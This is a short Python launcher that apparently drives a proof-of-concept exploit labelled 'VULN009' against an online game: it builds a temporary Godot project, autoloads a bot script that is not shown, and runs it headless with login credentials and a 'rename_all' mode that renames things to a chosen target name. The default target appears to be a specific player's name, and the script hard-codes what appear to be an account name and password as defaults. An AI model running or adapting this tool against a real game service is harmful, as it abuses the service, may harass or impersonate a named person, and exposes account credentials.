#!/usr/bin/env python3
import subprocess
import sys
import shutil
import tempfile
from pathlib import Path

GODOT_BIN = str(Path.home() / "Godot_v4.5.1-stable_linux.x86_64")
BOT_SCRIPT = Path(__file__).parent / "vuadaugia_bot.gd"
MAIN_TSCN = Path(__file__).parent / "main.tscn"

def main():
    target_name = sys.argv[1] if len(sys.argv) > 1 else "DũngCTThầmYêuRiku"
    account = sys.argv[2] if len(sys.argv) > 2 else "binhbumpro"
    password = sys.argv[3] if len(sys.argv) > 3 else "binhna123"
    timeout = int(sys.argv[4]) if len(sys.argv) > 4 else 60

    proj = Path(tempfile.mkdtemp(prefix="vuln009_"))
    shutil.copy(BOT_SCRIPT, proj / "vuadaugia_bot.gd")
    shutil.copy(MAIN_TSCN, proj / "main.tscn")
    (proj / "project.godot").write_text(
        "; Engine configuration file.\n"
        "config_version=5\n\n"
        "[application]\n"
        'config/name="VULN009"\n'
        'run/main_scene="res://main.tscn"\n\n'
        "[autoload]\n"
        'NetworkManager="*res://vuadaugia_bot.gd"\n'
    )

    cmd = [
        GODOT_BIN, "--headless", "--path", str(proj),
        f"--account={account}",
        f"--password={password}",
        "--mode=rename_all",
        f"--rename-to={target_name}",
    ]

    print(f"[*] Target name: {target_name}")
    print(f"[*] Account: {account}")
    print(f"[*] Timeout: {timeout}s")
    print(f"[*] Project: {proj}")
    print()

    try:
        subprocess.run(cmd, timeout=timeout)
    except subprocess.TimeoutExpired:
        print("\n[*] Timeout reached - rename loop completed")
    finally:
        shutil.rmtree(proj, ignore_errors=True)

if __name__ == "__main__":
    main()
